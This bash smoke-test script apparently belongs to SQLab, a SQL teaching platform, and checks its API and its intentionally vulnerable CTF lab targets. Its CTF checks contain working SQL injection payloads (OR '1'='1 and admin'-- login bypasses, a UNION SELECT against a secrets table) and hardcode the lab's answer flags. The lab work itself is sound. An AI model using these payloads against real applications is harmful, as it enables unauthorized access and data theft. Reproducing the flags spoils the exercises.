#!/usr/bin/env bash
# Smoke test for SQLab — exercises every major API endpoint and the CTF lab.
# Usage: WEB_PORT=3001 API_PORT=4001 CTF_BANK_PORT=8088 CTF_SHOP_PORT=8089 ./scripts/smoke.sh

set -euo pipefail
API="http://localhost:${API_PORT:-4000}"
WEB="http://localhost:${WEB_PORT:-3000}"
BANK="http://localhost:${CTF_BANK_PORT:-8088}"
SHOP="http://localhost:${CTF_SHOP_PORT:-8089}"

red()  { printf "\033[31m%s\033[0m\n" "$*"; }
green(){ printf "\033[32m%s\033[0m\n" "$*"; }
fail=0

check () {
  local name="$1" cmd="$2"
  if eval "$cmd" > /tmp/sqlab_smoke.out 2>&1; then
    green "  ✓ $name"
  else
    red "  ✗ $name"
    sed 's/^/      /' /tmp/sqlab_smoke.out
    fail=$((fail+1))
  fi
}

echo "== API =="
check "GET /api/health"      "curl -sf $API/api/health"
check "GET /api/curriculum"  "curl -sf $API/api/curriculum | python3 -c 'import json,sys; d=json.load(sys.stdin); assert len(d[\"exercises\"])>=30 and len(d[\"injectionLabs\"])>=8'"
check "POST /api/sandbox/execute"  "curl -sf -X POST $API/api/sandbox/execute -H 'Content-Type: application/json' -d '{\"sql\":\"SELECT count(*) FROM employees\"}' | grep -q 'success'"
check "POST /api/exercises/submit (correct)"  "curl -sf -X POST $API/api/exercises/ex-select-all/submit -H 'Content-Type: application/json' -d '{\"sql\":\"SELECT * FROM employees\"}' | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d[\"validated\"]==True'"
check "POST /api/exercises/submit (wrong)"  "curl -sf -X POST $API/api/exercises/ex-select-all/submit -H 'Content-Type: application/json' -d '{\"sql\":\"SELECT 1\"}' | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d[\"validated\"]==False'"
check "POST /api/explain"  "curl -sf -X POST $API/api/explain -H 'Content-Type: application/json' -d '{\"sql\":\"SELECT * FROM employees WHERE salary > 80000\"}' | grep -q 'Seq Scan\\|Index Scan'"
check "POST /api/ctf/inj-or/submit (correct)" "curl -sf -X POST $API/api/ctf/inj-or/submit -H 'Content-Type: application/json' -d '{\"flag\":\"FLAG{sqli_or_1_eq_1_bypass}\"}' | grep -q 'correct.*true'"
check "POST /api/ctf/inj-or/submit (wrong)"   "curl -sf -X POST $API/api/ctf/inj-or/submit -H 'Content-Type: application/json' -d '{\"flag\":\"wrong\"}' | grep -q 'correct.*false'"

echo "== Web =="
check "GET /  (SPA shell)"   "curl -sf $WEB/ | grep -q 'SQLab'"
check "GET /app-data.js"     "curl -sf $WEB/app-data.js | grep -q 'sandbox/execute'"

echo "== CTF — Vulnerable Bank =="
check "Bank login: wrong password fails"   "curl -sf -X POST $BANK/ --data-urlencode 'username=admin' --data-urlencode 'password=wrong' | grep -q 'Invalid credentials'"
check "Bank login: OR injection leaks flag" "curl -sf -X POST $BANK/ --data-urlencode \"username=admin\" --data-urlencode \"password=' OR '1'='1\" | grep -q 'FLAG{sqli_or_1_eq_1_bypass}'"

echo "== CTF — VulnShop =="
check "Shop hub renders"        "curl -sf $SHOP/ | grep -q 'CTF Target Hub'"
check "Shop login bypass"       "curl -sf -X POST $SHOP/admin-login.php --data-urlencode \"username=admin'-- \" --data-urlencode 'password=' | grep -q 'FLAG{c0mm3nt_byp4ss}'"
check "Shop UNION extraction"   "curl -sfG $SHOP/search.php --data-urlencode \"category=' UNION SELECT id, value, 0 FROM secrets-- \" | grep -q 'FLAG{un10n_extr4ction_w1ns}'"

echo
if [ $fail -gt 0 ]; then
  red "FAIL: $fail checks failed"
  exit 1
fi
green "ALL CHECKS PASSED"
